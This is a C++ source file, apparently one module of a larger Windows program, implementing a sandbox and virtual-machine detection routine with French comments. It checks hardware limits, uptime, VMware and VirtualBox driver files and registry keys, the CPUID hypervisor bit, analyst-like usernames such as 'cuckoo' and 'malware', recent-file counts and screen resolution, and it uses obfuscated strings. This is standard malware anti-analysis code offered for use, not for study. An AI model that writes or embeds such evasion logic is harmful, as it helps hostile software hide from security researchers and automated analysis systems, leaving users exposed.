#include "sandbox.hpp"
#include "xstr.hpp"
#include <windows.h>
#include <filesystem>
#include <intrin.h>
#include <string>
#include <algorithm>

namespace fs = std::filesystem;

bool is_sandbox() {
    // 1. Moins de 2 cores
    SYSTEM_INFO si{}; GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return true;

    // 2. RAM < 2 GB
    MEMORYSTATUSEX ms{}; ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return true;

    // 3. Uptime < 5 min
    if (GetTickCount64() < 5ULL * 60 * 1000) return true;

    // 4. Disk < 50 GB
    ULARGE_INTEGER free_b{};
    GetDiskFreeSpaceExA(XS("C:\\").c_str(), nullptr, nullptr, &free_b);
    if (free_b.QuadPart < 50ULL * 1024 * 1024 * 1024) return true;

    // 5. Fichiers VM/sandbox
    const char* vm_files[] = {
        "C:\\windows\\System32\\drivers\\vmmouse.sys",
        "C:\\windows\\System32\\drivers\\vmhgfs.sys",
        "C:\\windows\\System32\\drivers\\vboxguest.sys",
        "C:\\windows\\System32\\drivers\\vboxmouse.sys",
        "C:\\windows\\System32\\drivers\\VBoxWddm.sys",
        "C:\\windows\\System32\\drivers\\vboxsf.sys",
        "C:\\windows\\System32\\drivers\\vboxdrv.sys",
        "C:\\program files\\vmware\\vmware tools\\vmtoolsd.exe",
        "C:\\program files\\oracle\\virtualbox guest additions\\VBoxTray.exe",
        nullptr
    };
    for (int i = 0; vm_files[i]; i++)
        if (fs::exists(vm_files[i])) return true;

    // 6. CPUID hypervisor bit
    int cpuid_res[4] = {};
    __cpuid(cpuid_res, 1);
    if (cpuid_res[2] & (1 << 31)) return true;

    // 7. Clés de registre VM
    const char* vm_keys[] = {
        "SOFTWARE\\VMware, Inc.\\VMware Tools",
        "SOFTWARE\\Oracle\\VirtualBox Guest Additions",
        "SYSTEM\\ControlSet001\\Services\\VBoxGuest",
        nullptr
    };
    for (int i = 0; vm_keys[i]; i++) {
        HKEY hk;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, vm_keys[i],
                          0, KEY_READ, &hk) == ERROR_SUCCESS) {
            RegCloseKey(hk); return true;
        }
    }

    // 8. Username/hostname suspects
    char user[256] = {}, host[256] = {};
    DWORD sz = sizeof(user); GetUserNameA(user, &sz);
    sz = sizeof(host);       GetComputerNameA(host, &sz);
    std::string u = user, h = host;
    for (auto& c : u) c = tolower(c);
    for (auto& c : h) c = tolower(c);
    const char* bad[] = {
        "sandbox","malware","virus","sample","test",
        "cuckoo","analysis","wilbert","john","user",
        "admin","vmware","vbox","virtual", nullptr
    };
    for (int i = 0; bad[i]; i++)
        if (u.find(bad[i]) != std::string::npos ||
            h.find(bad[i]) != std::string::npos) return true;

    // 9. Nombre de fichiers récents faible (sandbox fresh)
    int recent_count = 0;
    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    fs::path recent = fs::path(appdata).parent_path() / "Roaming\\Microsoft\\Windows\\Recent";
    if (fs::exists(recent)) {
        for (auto& e : fs::directory_iterator(recent)) {
            (void)e; recent_count++;
        }
    }
    if (recent_count < 10) return true;

    // 10. Screen resolution < 800x600 (headless sandbox)
    if (GetSystemMetrics(SM_CXSCREEN) < 800 ||
        GetSystemMetrics(SM_CYSCREEN) < 600) return true;

    return false;
}